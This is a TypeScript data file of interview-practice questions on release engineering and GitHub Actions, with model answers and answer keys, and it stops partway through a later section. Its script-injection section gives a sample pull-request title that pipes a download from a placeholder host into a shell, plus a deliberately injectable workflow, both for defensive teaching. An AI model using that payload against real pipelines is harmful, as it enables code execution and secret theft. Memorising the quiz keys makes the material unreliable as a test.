import type { Topic } from '../schema'

export const topic: Topic = {
  slug: 'release-cicd',
  number: 11,
  title: 'Release engineering & CI/CD',
  tier: 'Tier 2 · Infrastructure & DevOps',
  emoji: '🚀',
  blurb: 'Deploy strategies, flags, Actions at depth, DORA.',
  chains: [
    // ───────────────────────── A. Deployment strategies ─────────────────────────
    {
      id: 'rel-strategies',
      title: 'Rolling, blue/green, canary and shadow',
      level: 'warmup',
      setup:
        'You are interviewing for a platform role at a payments company. The interviewer wants to know how you choose a way to ship, not just which buzzwords you know.',
      steps: [
        {
          id: 'rel-strategies-1',
          kind: 'open',
          interviewer:
            'Walk me through rolling, blue/green, canary and shadow deployments. For each one, tell me what it costs, what risk it leaves, and how fast you can roll back.',
          modelAnswer:
            "A **rolling** update replaces instances a few at a time. It is cheap, because you only need a little surge capacity, but old and new versions serve traffic together, so everything must tolerate mixed versions. Rollback means rolling forward again in reverse, which is slow.\n\n**Blue/green** runs a full second environment and flips traffic at the router or load balancer. You pay for roughly double capacity during the cutover, but rollback is just flipping back, which takes seconds. The risk is that the flip exposes 100% of users at once, and shared state such as the database is still shared.\n\n**Canary** sends a small slice of real traffic to the new version and widens it while metrics stay healthy. The blast radius is small and the signal is real, but it needs good metrics, a traffic splitter and automation to be worth it. Rollback is fast, because you shift the weight to zero.\n\n**Shadow** mirrors production traffic to the new version and throws the responses away. It tests behaviour and load with no user impact, but it cannot validate anything with side effects unless you stub them.\n\nMy default for a payments API is canary with automatic analysis, and blue/green for risky infrastructure changes.",
          keyPoints: [
            'Rolling: cheap, mixed versions, slow rollback',
            'Blue/green: double capacity, instant rollback, all-at-once exposure',
            'Canary: small blast radius, needs metrics and automation',
            'Shadow: zero user impact but side effects need care',
            'Gives a recommendation tied to the workload',
          ],
        },
        {
          id: 'rel-strategies-2',
          kind: 'mcq',
          bridge: 'Good, you have the trade-offs. Let me check that you can map a requirement onto one of them.',
          interviewer:
            'The business says: if a release is bad we must be back on the old version within seconds, and we can afford the extra infrastructure for a few minutes. Which strategy fits best?',
          options: [
            {
              text: 'Rolling update with maxSurge of 25%',
              why: 'A rolling update has to replace pods again to go back, so rollback takes as long as the rollout did. It is the cheapest option, not the fastest to reverse.',
            },
            {
              text: 'Blue/green with a traffic switch',
              why: 'The old environment is still running and warm, so reverting is a single routing change. That matches the seconds requirement and the willingness to pay for double capacity.',
            },
            {
              text: 'Shadow deployment',
              why: 'Shadow never serves real users, so there is nothing to roll back, but it also does not release anything. It is a validation technique, not a release strategy.',
            },
            {
              text: 'Recreate (stop all, then start all)',
              why: 'Recreate causes downtime and a rollback means another full restart. It satisfies neither the speed nor the availability requirement.',
            },
          ],
          answerIndex: 1,
        },
        {
          id: 'rel-strategies-3',
          kind: 'oneword',
          bridge: 'Right. Now the one strategy that does not release anything to users.',
          interviewer:
            'What is the name for duplicating live production traffic to a new version and discarding its responses, so you can compare behaviour without user impact?',
          accepted: ['shadow', 'shadowing', 'shadow deployment', 'shadow traffic', 'traffic mirroring', 'mirroring', 'traffic shadowing'],
          explanation:
            'Shadow deployment (also called traffic mirroring) copies real requests to the candidate version and ignores its responses. It is good for catching crashes, latency regressions and diffs in output, but any write or external call must be stubbed or made idempotent, or the shadow will duplicate real side effects.',
        },
        {
          id: 'rel-strategies-4',
          kind: 'open',
          bridge: 'Fair point on side effects. Back to rolling updates, because most of our services use them.',
          interviewer:
            'Our API holds long-lived websocket connections, and every rolling deploy drops clients and causes a reconnect storm. How do you make a rolling update gentle?',
          modelAnswer:
            "The goal is that no pod disappears while it still has work, and no new pod receives traffic before it is ready. On Kubernetes I would set `maxUnavailable: 0` with a modest `maxSurge`, so capacity never dips below what we have now. A real readiness probe makes sure a new pod only joins the endpoints when it can serve.\n\nOn the way down, the pod gets a SIGTERM and is removed from endpoints at about the same time, and those two are not synchronized. A short `preStop` sleep gives the load balancer time to stop sending new connections. Two details people miss: the `sleep` binary has to exist in the image (distroless images lack it, and newer Kubernetes versions have a native sleep lifecycle action, so check yours), and the preStop time counts against `terminationGracePeriodSeconds`. Then the app handles SIGTERM by refusing new work, telling websocket clients to reconnect with jitter, and draining. `terminationGracePeriodSeconds` has to be longer than the drain.\n\nI would also make clients reconnect with exponential backoff and jitter, so a deploy cannot become a thundering herd. To confirm, I would watch the connection count, reconnect rate and 5xx rate during a deploy, and compare against a baseline day. If connections are very long-lived I might deploy in smaller waves, or move to blue/green and drain the old side slowly.",
          keyPoints: [
            'maxUnavailable 0 plus readiness probe protects capacity',
            'preStop delay covers endpoint removal lag',
            'App drains on SIGTERM; grace period longer than drain',
            'Client reconnect with backoff and jitter',
            'Measures reconnect rate and errors during deploys',
          ],
          code: {
            lang: 'yaml',
            caption: 'Deployment settings for graceful rolling updates.',
            source: `spec:
  strategy:
    type: RollingUpdate
    rollingUpdate:
      maxUnavailable: 0
      maxSurge: 25%
  template:
    spec:
      terminationGracePeriodSeconds: 60
      containers:
        - name: api
          lifecycle:
            preStop:
              exec:
                command: ["sleep", "10"]`,
          },
        },
      ],
      takeaway:
        'Pick the strategy by rollback speed, blast radius and cost; rolling is cheapest, blue/green reverts fastest, canary limits exposure, shadow validates without releasing. Graceful draining matters as much as the strategy.',
    },

    // ───────────────────────── B. Feature flags ─────────────────────────
    {
      id: 'rel-flags',
      title: 'Decoupling deploy from release with flags',
      level: 'core',
      setup:
        'The interviewer is a staff engineer who has been burned by a flag that nobody dared to remove. They want to hear you separate deploying code from exposing it.',
      steps: [
        {
          id: 'rel-flags-1',
          kind: 'open',
          interviewer:
            'Explain why you would separate deploying from releasing. How do feature flags, dark launches and kill switches each help, and what is the cost?',
          modelAnswer:
            "Deploying is moving code to production; releasing is letting users experience it. If those are one event, every release is a risky deploy and a rollback means a redeploy. With a flag, I can merge to trunk and ship the code dark, turned off, then enable it for staff, then 1%, then everyone, with no new deploy at any point.\n\nA **dark launch** runs the new path in production without showing the result, for example computing the new price and logging the difference. A **kill switch** is a long-lived operational flag whose only job is to turn off a risky or expensive feature in seconds when something goes wrong, which is faster than any rollback.\n\nThe cost is real. Every flag doubles the paths you have to test, and flags rot. I treat release flags as temporary: each has an owner, a ticket and an expiry date, and removing it is part of the definition of done. Kill switches and permission flags are the long-lived kind and I label them differently. I would measure the number of flags past their expiry, and I would make flag evaluation fast and fail to a safe default if the flag service is down.",
          keyPoints: [
            'Deploy moves code; release exposes behaviour',
            'Dark launch exercises code without user-visible effect',
            'Kill switch gives seconds-fast mitigation',
            'Flag debt: owner, expiry and removal as done criteria',
            'Safe default when the flag service fails',
          ],
        },
        {
          id: 'rel-flags-2',
          kind: 'mcq',
          bridge: 'You mentioned flag debt. Let me see how you would keep it under control.',
          interviewer:
            'A year in, we have 400 flags and nobody knows which ones are live. Which practice does the most to prevent that from happening again?',
          options: [
            {
              text: 'Naming flags with a team prefix',
              why: 'Prefixes help ownership lookups, but they do not remove anything. Flags still pile up with no pressure to delete them.',
            },
            {
              text: 'Every release flag gets an owner and expiry, and an automated check or ticket fails when it is overdue',
              why: 'Cleanup becomes a tracked, enforced task instead of good intentions. Pairing expiry with removal in the definition of done is what actually stops accumulation.',
            },
            {
              text: 'Moving all flags to a single central config file',
              why: 'Centralizing improves visibility, but a big file of stale flags is still debt, and it adds a deploy coupling you were trying to avoid.',
            },
            {
              text: 'Never allowing flags in production code',
              why: 'This gives up the main benefit, decoupled release and instant kill switches. It trades a manageable problem for a worse one.',
            },
          ],
          answerIndex: 1,
        },
        {
          id: 'rel-flags-3',
          kind: 'code-bug',
          bridge: 'Good. Here is a snippet from a team that says their kill switch did not work during an incident.',
          interviewer:
            'They flipped the flag off in the dashboard and traffic kept hitting the new checkout path until the next deploy. Click the line responsible.',
          code: {
            lang: 'typescript',
            source: `import { flags } from './flags'

const newCheckout = await flags.isEnabled('new-checkout')

export function checkout(cart: Cart) {
  return newCheckout ? checkoutV2(cart) : checkoutV1(cart)
}`,
          },
          bugLines: [3],
          explanation:
            'The flag is read once at module load, so its value is frozen for the life of the process. A kill switch must be evaluated at decision time (per request, or from a locally cached value that a streaming client keeps fresh), with a safe default if the lookup fails.',
          fixedSource: `export async function checkout(cart: Cart) {
  const useV2 = await flags.isEnabled('new-checkout', { default: false })
  return useV2 ? checkoutV2(cart) : checkoutV1(cart)
}`,
        },
        {
          id: 'rel-flags-4',
          kind: 'open',
          bridge: 'Exactly. One more thing: the flag provider itself is a dependency.',
          interviewer:
            'What happens to your service if the flag provider is down, and how do you design for that?',
          modelAnswer:
            "A flag provider on the hot path is a new single point of failure unless I design it out. Most SDKs keep a local in-memory copy of the rules and update it in the background by streaming or polling, so evaluation is a local function call and an outage only means the rules go stale.\n\nI would decide three things up front. First, the **default value** for each flag if no rules were ever loaded, for example on a cold start during an outage. New features default off, and kill switches default to the safe behaviour. Second, a **timeout** on initialization so startup does not hang forever waiting for the provider. Third, bootstrapping: some teams ship a snapshot of the rules with the artifact or cache it on disk so a restart during an outage still has recent values.\n\nI would also avoid making flag state a hidden input to business logic that is hard to reproduce. Log the evaluated flag values with the request, so during an incident I can tell which path a user took. And I would test the outage path, by running a game day where the provider is unreachable and checking that the service stays up on defaults.",
          keyPoints: [
            'Local cached evaluation; outage means stale rules, not failure',
            'Explicit safe defaults per flag',
            'Startup timeout and optional bootstrap snapshot',
            'Log evaluated flags for debugging',
            'Tests the outage path',
          ],
        },
      ],
      takeaway:
        'Flags separate deploy from release and give you seconds-fast kill switches, but they are debt unless each has an owner and an expiry. Evaluate at decision time, default safely, and never make the provider a hard dependency.',
    },

    // ───────────────────────── C. DB migrations and releases ─────────────────────────
    {
      id: 'rel-migrations',
      title: 'Expand/contract and the schema rollback trap',
      level: 'deep',
      setup:
        'A principal engineer asks about a past outage where a deploy was rolled back but the database could not follow.',
      steps: [
        {
          id: 'rel-migrations-1',
          kind: 'open',
          interviewer:
            'We want to rename the column users.name to users.full_name with zero downtime and many app instances. How do you release that safely?',
          modelAnswer:
            "I would never rename in one step, because during any deploy old and new code run against the same database at the same time. I use **expand/contract**, spread over several releases.\n\nFirst, expand: add the new nullable column `full_name`. This is backward compatible, since old code ignores it. Second, release code that writes to both columns, and reads from the new one with a fallback to the old one. Third, backfill existing rows in small batches, throttled so replication lag and locks stay low. Fourth, once all rows are filled and I have verified it, release code that only uses `full_name`. Last, contract: drop the old column in a separate, later release, after I am sure no running version and no job or report reads it.\n\nEach step on its own is safe to roll back at the application level, because the schema is a superset of what any version needs. I would check lock behaviour for each statement in my database, for example whether adding a column with a default rewrites the table in older versions of the engine, and set a lock timeout so a migration cannot queue behind a long transaction and block everything behind it. I would measure replication lag and migration duration on a production-sized copy first.",
          keyPoints: [
            'Never rename in one step: old and new code overlap',
            'Expand, dual-write, backfill in batches, switch reads, then contract',
            'Each step is app-rollback safe',
            'Lock timeouts and throttled backfills',
            'Contract only after nothing reads the old column',
          ],
        },
        {
          id: 'rel-migrations-2',
          kind: 'mcq',
          bridge: 'Good. Let me check the step-by-step safety for one individual statement.',
          interviewer:
            'Old and new versions of the app are running together during a rolling deploy. Which schema change is safe to apply before the new code is out?',
          options: [
            {
              text: 'Rename a column the current code reads',
              why: 'The running old version still queries the old name and would start failing the moment the rename is applied.',
            },
            {
              text: 'Drop a column the old version still selects',
              why: 'Old instances would error on every query that references it. Drops belong in the contract phase, after no version uses the column.',
            },
            {
              text: 'Add a new nullable column',
              why: 'Old code never mentions it, and inserts without it still work because it is nullable. This is the canonical safe expand step.',
            },
            {
              text: 'Add a NOT NULL column with no default',
              why: 'Existing rows cannot satisfy it, and inserts from old code that do not know the column will fail, so it breaks the running version.',
            },
          ],
          answerIndex: 2,
        },
        {
          id: 'rel-migrations-3',
          kind: 'code-fill',
          bridge: 'Right. Now the part people get wrong on big tables: enforcing the constraint without a long lock.',
          interviewer:
            'Fill in the PostgreSQL statements to add a not-null guarantee in two phases, without scanning the whole table under a heavy lock.',
          lang: 'sql',
          template: `ALTER TABLE users ADD COLUMN full_name text;
ALTER TABLE users ADD CONSTRAINT full_name_set CHECK (full_name IS NOT NULL) ___;
-- backfill in small batches, then:
ALTER TABLE users ___ full_name_set;`,
          blanks: [['NOT VALID'], ['VALIDATE CONSTRAINT']],
          explanation:
            'In PostgreSQL, a CHECK added NOT VALID is enforced for new writes but does not scan existing rows, so it takes only a brief lock. After the backfill, VALIDATE CONSTRAINT scans the table with a weaker lock that allows normal reads and writes. Other databases have different rules, so check yours.',
        },
        {
          id: 'rel-migrations-4',
          kind: 'open',
          bridge: 'That is the mechanics. Now the judgment call that causes outages.',
          interviewer:
            'A release breaks production and the team wants to roll back, but the release included a migration that dropped a column and rewrote data. Why is a rollback that needs a schema rollback a trap, and what do you do instead?',
          modelAnswer:
            "Because the rollback path is the one you test least and need most. A destructive migration, like a drop or a lossy data rewrite, cannot be reversed by running a down script, since the data is gone. Even a reversible one, run under incident pressure against a live, busy table, can lock it for a long time or fail halfway. And the old code often cannot run on the new schema anyway.\n\nSo my rule is that **application rollback must never depend on schema rollback**. I get that by making every schema change backward compatible with the previous app version, which is what expand/contract does, and by keeping destructive steps in a later release, after the new version has soaked. Then rolling back is just redeploying the old image, and the schema stays where it is.\n\nIf the damage is already done, the answer is to roll forward with a hotfix, or restore from backup or point-in-time recovery, accepting data loss since the backup. That is why I want a tested restore procedure and why risky migrations get a backup or snapshot and a rehearsal on production-like data first. I would also gate contract migrations behind their own approval, separate from the feature release.",
          keyPoints: [
            'Destructive migrations cannot truly be reversed',
            'Rolling back the schema under pressure is risky and untested',
            'App rollback must not depend on schema rollback',
            'Destructive steps deferred to a later release',
            'Roll forward or restore from backup when needed',
          ],
        },
      ],
      takeaway:
        'Treat the schema as a superset that every live app version can run on: expand first, contract later, and never let an app rollback depend on a schema rollback.',
    },

    // ───────────────────────── D. Pinning actions ─────────────────────────
    {
      id: 'rel-actions-pinning',
      title: 'Pinning actions and least-privilege tokens',
      level: 'core',
      setup:
        'The interviewer is reviewing your team’s GitHub Actions workflows after hearing about a popular third-party action being compromised.',
      steps: [
        {
          id: 'rel-actions-pinning-1',
          kind: 'open',
          interviewer:
            'Our workflows use third-party actions by tag, like uses: some-org/tool@v2, and the default token has broad permissions. What is the risk and how do you harden it?',
          modelAnswer:
            "A tag or branch is a mutable pointer. If the action's maintainer account is compromised, or the tag is force-moved, the next run of our workflow executes the attacker's code with whatever the job can reach: the repo token, secrets, and cloud credentials. There have been real incidents where a widely used action's tags were repointed this way.\n\nSo I **pin third-party actions to a full commit SHA**, with the version in a trailing comment so humans can read it. A SHA is content-addressed, so it cannot be silently changed. Then I let Dependabot or Renovate propose updates as reviewable pull requests, so pinning does not mean never patching. I also prefer fewer third-party actions: for simple things, a few lines of shell are less supply-chain surface than a dependency.\n\nSecond, I set `permissions` explicitly. At the workflow level I use `contents: read` and grant extra scopes per job only where needed, for example `id-token: write` for cloud login. The repository default for the token should be read-only in settings. That way, even if a step is compromised, the blast radius is small. I would also restrict which actions are allowed at the org level.",
          keyPoints: [
            'Tags and branches are mutable, SHAs are not',
            'Pin to full SHA with a version comment',
            'Automate updates with Dependabot or Renovate',
            'Explicit least-privilege permissions per job',
            'Allowlist actions and reduce third-party use',
          ],
          code: {
            lang: 'yaml',
            caption: 'Pinned action with a minimal token.',
            source: `permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@<full-commit-sha> # v4
      - run: npm ci && npm test`,
          },
        },
        {
          id: 'rel-actions-pinning-2',
          kind: 'mcq',
          bridge: 'Good. Why exactly does a SHA help when a tag does not?',
          interviewer:
            'Why is pinning to a full commit SHA stronger than pinning to a version tag?',
          options: [
            {
              text: 'SHAs make the workflow run faster because there is no tag lookup',
              why: 'Speed is not the point. The benefit is about integrity, not performance.',
            },
            {
              text: 'A tag can be deleted and recreated to point at different code, but a commit SHA identifies fixed content',
              why: 'Tags are mutable references. A full SHA is a cryptographic hash of the commit, so what you reviewed is exactly what runs.',
            },
            {
              text: 'Tags are not supported for third-party actions',
              why: 'Tags are supported and common. They are just not tamper-resistant.',
            },
            {
              text: 'A SHA pin automatically picks up security patches',
              why: 'It is the opposite: a SHA never changes, so you must update it deliberately, which is why automated update PRs matter.',
            },
          ],
          answerIndex: 1,
        },
        {
          id: 'rel-actions-pinning-3',
          kind: 'code-bug',
          bridge: 'Let me show you a workflow someone proposed in a pull request.',
          interviewer:
            'Everything else here looks hardened. Click the line you would block in review.',
          code: {
            lang: 'yaml',
            source: `name: ci
on: [pull_request]
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@<full-commit-sha> # v4
      - uses: third-party/setup-tool@main
      - run: npm ci && npm test`,
          },
          bugLines: [10],
          explanation:
            'A third-party action referenced by the main branch runs whatever is on that branch at the moment of each run. A compromise or a bad push changes what your pipeline executes with no review on your side. Pin it to a full commit SHA and let an update bot propose bumps.',
          fixedSource: '      - uses: third-party/setup-tool@<full-commit-sha> # v1.2.3',
        },
        {
          id: 'rel-actions-pinning-4',
          kind: 'code-fill',
          bridge: 'Right. Pinning only stays practical if updates are automated, so finish this config.',
          interviewer: 'Complete the Dependabot config that keeps workflow action versions current.',
          lang: 'yaml',
          template: `version: 2
updates:
  - package-ecosystem: "___"
    directory: "___"
    schedule:
      interval: weekly`,
          blanks: [['github-actions'], ['/']],
          explanation:
            'The github-actions ecosystem makes Dependabot scan workflow files for uses: references and open pull requests to update them. In recent versions it also understands SHA pins with a version comment, so you keep immutable pins and still get reviewed upgrades. The directory for workflows is the repository root.',
        },
      ],
      takeaway:
        'Pin third-party actions to full commit SHAs, automate the bumps, and give the token the smallest permissions block that works.',
    },

    // ───────────────────────── E. Script injection ─────────────────────────
    {
      id: 'rel-actions-injection',
      title: 'Script injection and pull_request_target',
      level: 'deep',
      setup:
        'A security engineer is probing whether you know how untrusted text from an issue or pull request reaches a shell in CI.',
      steps: [
        {
          id: 'rel-actions-injection-1',
          kind: 'open',
          interviewer:
            'Describe how script injection works in GitHub Actions, and what makes pull_request_target especially dangerous.',
          modelAnswer:
            "Expressions like `github.event.pull_request.title` inside `\${{ }}` are expanded into the workflow text before the shell runs. If I put one inside a `run:` block, whoever controls that value controls my script. A pull request title of `\"; curl evil.sh | sh; \"` becomes real shell commands in a job that may have a token and secrets. Titles, branch names, issue bodies, commit messages and comment text are all attacker-controlled.\n\nThe fix is to never interpolate untrusted data into the script. I pass it through an **environment variable** and reference it as a normal shell variable, which is data rather than code. For anything complex I use an action with typed inputs, or a script file that reads from env.\n\n`pull_request_target` runs in the context of the base repository, with a write-capable token and access to secrets, even when the pull request comes from a fork. That is fine as long as you do not check out and execute the fork's code. The classic mistake is checking out the PR head and running its build scripts, which hands your secrets to the contributor. I use plain `pull_request` for building and testing untrusted code, and keep `pull_request_target` for things like labeling that never run PR code, with minimal permissions.",
          keyPoints: [
            'Expression expansion happens before the shell runs',
            'Titles, branch names, bodies and comments are attacker-controlled',
            'Pass values through env variables, not inline expressions',
            'pull_request_target has secrets and a write token',
            'Never run fork code in a privileged context',
          ],
        },
        {
          id: 'rel-actions-injection-2',
          kind: 'code-bug',
          bridge: 'Good. Here is a greeting bot a contributor added.',
          interviewer: 'Click the line that lets a pull request author run commands in the job.',
          code: {
            lang: 'yaml',
            source: `name: greet
on:
  pull_request_target:
    types: [opened]
permissions:
  pull-requests: write
jobs:
  greet:
    runs-on: ubuntu-latest
    steps:
      - run: echo "Thanks for \${{ github.event.pull_request.title }}"`,
          },
          bugLines: [11],
          explanation:
            'The title is substituted into the shell script text before it runs. A title containing a quote and a command ends the echo string and runs the command, in a context that has a write-capable token. Pass the value through env and reference it as a shell variable.',
          fixedSource: `      - env:
          TITLE: \${{ github.event.pull_request.title }}
        run: echo "Thanks for $TITLE"`,
        },
        {
          id: 'rel-actions-injection-3',
          kind: 'code-fill',
          bridge: 'Right. Write the safe version.',
          interviewer: 'Fill in the blanks so the title is handled as data.',
          lang: 'yaml',
          template: `      - env:
          TITLE: ___
        run: echo "Thanks for ___"`,
          blanks: [
            ['\${{ github.event.pull_request.title }}', '\${{github.event.pull_request.title}}'],
            ['$TITLE', '\${TITLE}', '"$TITLE"'],
          ],
          explanation:
            'The expression is evaluated once into an environment variable, and the shell reads it as a variable value, which is never re-parsed as code. Quote the variable in the shell so spaces and special characters are kept as a single string.',
        },
      ],
      takeaway:
        'Untrusted text must never be spliced into a run script: pass it via env. Do not run fork code under pull_request_target.',
    },

    // ───────────────────────── F. OIDC to cloud ─────────────────────────
    {
      id: 'rel-oidc',
      title: 'OIDC to the cloud with no long-lived secrets',
      level: 'core',
      setup:
        'You are asked to remove the AWS access keys stored in repository secrets and move the pipeline to short-lived credentials.',
      steps: [
        {
          id: 'rel-oidc-1',
          kind: 'open',
          interviewer:
            'Our pipeline pushes to ECR using an IAM user access key stored as a GitHub secret. How would you replace that with OIDC, and why is it better?',
          modelAnswer:
            "With OIDC, GitHub issues each job a short-lived signed token that describes the run: repository, branch or environment, workflow and so on. AWS is configured to trust GitHub as an identity provider, and an IAM role has a trust policy saying who may assume it. The job exchanges the token for temporary credentials through `AssumeRoleWithWebIdentity`. Nothing long-lived is stored anywhere.\n\nIt is better for three reasons. There is no key to leak, rotate or forget about. Credentials expire in an hour or less, so a stolen one is nearly useless. And the trust policy ties access to *which workflow context* is running, not to whoever holds a secret.\n\nThe detail that matters is the trust policy conditions. I check the `aud` claim and constrain the `sub` claim to the exact repository and branch or environment, for example the production environment of one repository. A loose wildcard like every repo in the org means any workflow there can assume the role. On the workflow side the job needs `permissions: id-token: write`, and I give each environment its own role with minimal permissions: push to one ECR repository for CI, and a separate deploy role for production.",
          keyPoints: [
            'Short-lived signed job token exchanged for temporary credentials',
            'No stored secret to leak or rotate',
            'Trust policy constrains sub to repo and branch or environment',
            'Checks audience; avoids wildcard subjects',
            'id-token: write and separate least-privilege roles',
          ],
        },
        {
          id: 'rel-oidc-2',
          kind: 'mcq',
          bridge: 'You said the trust policy is where it can go wrong. Pick the safest one.',
          interviewer:
            'Which trust-policy condition best scopes the production deploy role to one repository, only for its production environment?',
          options: [
            {
              text: 'Trust the GitHub provider with no condition on the token claims',
              why: 'Any workflow in any repository on GitHub could then assume the role. This is a serious misconfiguration.',
            },
            {
              text: 'Match only the audience claim equal to sts.amazonaws.com',
              why: 'The audience just says the token is meant for AWS STS. It says nothing about which repository or environment issued it.',
            },
            {
              text: 'Match the sub claim exactly, for example repo:acme/app:environment:production',
              why: 'The subject encodes repository and environment, so an exact match restricts who can assume the role. Combined with an audience check, this is the right pattern.',
            },
            {
              text: 'Match sub with a wildcard like repo:acme/*',
              why: 'This lets every repository in the org, including ones with weak review, assume a production role.',
            },
          ],
          answerIndex: 2,
        },
        {
          id: 'rel-oidc-3',
          kind: 'code-fill',
          bridge: 'Right. Now the workflow side.',
          interviewer: 'Fill in the blanks to request the token and assume the role.',
          lang: 'yaml',
          template: `permissions:
  id-token: ___
  contents: read
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - uses: aws-actions/configure-aws-credentials@<full-commit-sha>
        with:
          ___: arn:aws:iam::123456789012:role/gha-deploy
          aws-region: eu-west-1`,
          blanks: [['write'], ['role-to-assume']],
          explanation:
            'id-token: write lets the job request an OIDC token from GitHub; it does not grant any repository write access. The configure-aws-credentials action takes the role to assume as role-to-assume and exchanges the token for temporary credentials.',
        },
        {
          id: 'rel-oidc-4',
          kind: 'open',
          bridge: 'Good. Last, the failure mode that wakes people at night.',
          interviewer:
            'The job fails with "Not authorized to perform sts:AssumeRoleWithWebIdentity". How do you debug it?',
          modelAnswer:
            "That error nearly always means the token claims did not match the trust policy, so I compare what GitHub actually sent with what the role expects. I start with the exact `sub`. It changes with the trigger: a push to a branch looks like `repo:org/app:ref:refs/heads/main`, a pull request has its own format, and a job that uses an `environment:` gets an environment-based subject instead of a branch one. A very common cause is that I added an environment to the job and the trust policy still expects the branch form.\n\nThen I check the rest: the audience matches what the action requests, the identity provider in IAM exists for the right issuer URL, the role ARN and account are right, and the job really has `id-token: write` (a missing permission gives a different error about the token request, but a restricted default is easy to overlook).\n\nTo see real values, I temporarily decode the token's claims in a throwaway debug job, never printing the token itself, and look at CloudTrail for the failed `AssumeRoleWithWebIdentity` event. Then I fix the trust policy to the narrowest exact subject. I do not loosen it to a wildcard just to turn the pipeline green.",
          keyPoints: [
            'Compare actual token claims with the trust policy',
            'sub differs by trigger: branch, pull request, environment',
            'Check audience, provider issuer and role ARN',
            'Use CloudTrail and decoded claims, never print the token',
            'Fix narrowly instead of using a wildcard',
          ],
        },
      ],
      takeaway:
        'OIDC replaces stored keys with short-lived credentials; the security lives in an exact sub condition on the trust policy and a minimal role per environment.',
    },

    // ───────────────────────── G. Reuse, matrix, cache, concurrency ─────────────────────────
    {
      id: 'rel-workflow-reuse',
      title: 'Reusable workflows, matrices, caching and concurrency',
      level: 'core',
      setup:
        'Thirty repositories each have a slightly different copy of the same pipeline. The interviewer asks you to fix that and make it faster.',
      steps: [
        {
          id: 'rel-workflow-reuse-1',
          kind: 'open',
          interviewer:
            'How would you stop thirty repos from copy-pasting the same CI pipeline, and how would you make it faster with matrices and caching?',
          modelAnswer:
            "I would centralize in a shared repository, with two building blocks. A **reusable workflow**, triggered by `workflow_call`, packages whole jobs and is called from another workflow at the job level, with typed inputs and explicit secrets. A **composite action** packages a sequence of steps that run inside the caller's job, which suits small repeated setup like install-and-cache. Reusable workflows are for pipelines, composite actions for steps. I would version both with tags for compatibility, and pin the callers to a SHA or a protected tag.\n\nFor speed, a **matrix** fans one job out over versions or shards, such as Node versions or test shards, running them in parallel. I set `fail-fast` deliberately, and keep the matrix small, since every cell costs runner minutes.\n\nFor **caching**, I key on a hash of the lockfile so the cache invalidates exactly when dependencies change, and add restore keys as a fallback. Caches are an optimization and never a source of truth, so the build must still be correct on a miss. I also remember that caches written by untrusted pull requests are a poisoning risk, so I keep privileged workflows from restoring caches that forks could have written. I measure wall-clock time per stage and cache hit rate.",
          keyPoints: [
            'Reusable workflow for jobs, composite action for steps',
            'Version and pin shared workflows',
            'Matrix for parallelism with deliberate fail-fast',
            'Cache keyed on lockfile hash with restore keys',
            'Cache poisoning risk; build is correct on a miss',
          ],
          code: {
            lang: 'yaml',
            caption: 'A reusable workflow called with a matrix.',
            source: `# .github/workflows/test.yml in the shared repo
on:
  workflow_call:
    inputs:
      node-version:
        type: string
        required: true
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@<full-commit-sha> # v4
      - uses: actions/setup-node@<full-commit-sha> # v4
        with:
          node-version: \${{ inputs.node-version }}
          cache: npm
      - run: npm ci && npm test`,
          },
        },
        {
          id: 'rel-workflow-reuse-2',
          kind: 'mcq',
          bridge: 'Good. Let me check you can tell the two reuse mechanisms apart.',
          interviewer:
            'What is the key difference between a reusable workflow and a composite action?',
          options: [
            {
              text: 'A reusable workflow is called at the job level and brings its own jobs and runners; a composite action runs as steps inside the caller’s job',
              why: 'Correct. This is why a composite action shares the job filesystem and environment, while a reusable workflow is isolated and can define several jobs.',
            },
            {
              text: 'A composite action can define multiple jobs; a reusable workflow cannot',
              why: 'It is the other way round. Only workflows define jobs; a composite action is just a list of steps.',
            },
            {
              text: 'They are the same thing with different file names',
              why: 'They differ in scope, where they are invoked, and how they share the runner and secrets.',
            },
            {
              text: 'Reusable workflows can only be used inside the same repository',
              why: 'They can be called across repositories, subject to access settings, which is exactly what makes them useful for org-wide pipelines.',
            },
          ],
          answerIndex: 0,
        },
        {
          id: 'rel-workflow-reuse-3',
          kind: 'code-fill',
          bridge: 'Now the cost side: pushes to a pull request keep starting new runs and wasting minutes.',
          interviewer: 'Fill in the concurrency block so a new push cancels the older run for the same pull request.',
          lang: 'yaml',
          template: `concurrency:
  group: \${{ github.workflow }}-\${{ ___ }}
  cancel-in-progress: ___`,
          blanks: [
            ['github.ref', 'github.head_ref', 'github.event.pull_request.number'],
            ['true'],
          ],
          explanation:
            'A concurrency group allows only one running run per group key; including the workflow name and the ref keeps different PRs and workflows independent. With cancel-in-progress true, a newer run cancels the older one in that group, which saves runner minutes on CI. Do not use it blindly on deploy workflows.',
        },
        {
          id: 'rel-workflow-reuse-4',
          kind: 'code-bug',
          bridge: 'Which brings me to a deploy workflow that someone copied from the CI one.',
          interviewer: 'Two merges landed close together and production ended up half-deployed. Click the line responsible.',
          code: {
            lang: 'yaml',
            source: `name: deploy-prod
on:
  push:
    branches: [main]
concurrency:
  group: deploy-prod
  cancel-in-progress: true
jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: production
    steps:
      - run: ./scripts/deploy.sh`,
          },
          bugLines: [7],
          explanation:
            'Cancelling an in-progress deploy can kill it midway and leave the environment in a mixed state. For deployments you want runs to queue (cancel-in-progress false) so each one finishes. Note that a group keeps at most one running and one pending run, so an older pending run can be replaced by a newer one, which is usually what you want for deploys.',
          fixedSource: '  cancel-in-progress: false',
        },
      ],
      takeaway:
        'Share pipelines with reusable workflows and composite actions, parallelize with small matrices, cache by lockfile hash, and cancel superseded CI runs but never in-flight deploys.',
    },

    // ───────────────────────── H. Environments and runners ─────────────────────────
    {
      id: 'rel-environments-runners',
      title: 'Environments, approvals and self-hosted runners',
      level: 'deep',
      setup:
        'The interviewer asks about promotion gates, and then about a proposal to run builds on the company’s own servers.',
      steps: [
        {
          id: 'rel-environments-runners-1',
          kind: 'open',
          interviewer:
            'How do you set up a staging-then-production promotion in GitHub Actions with a manual approval, and what protections do you configure on the environment?',
          modelAnswer:
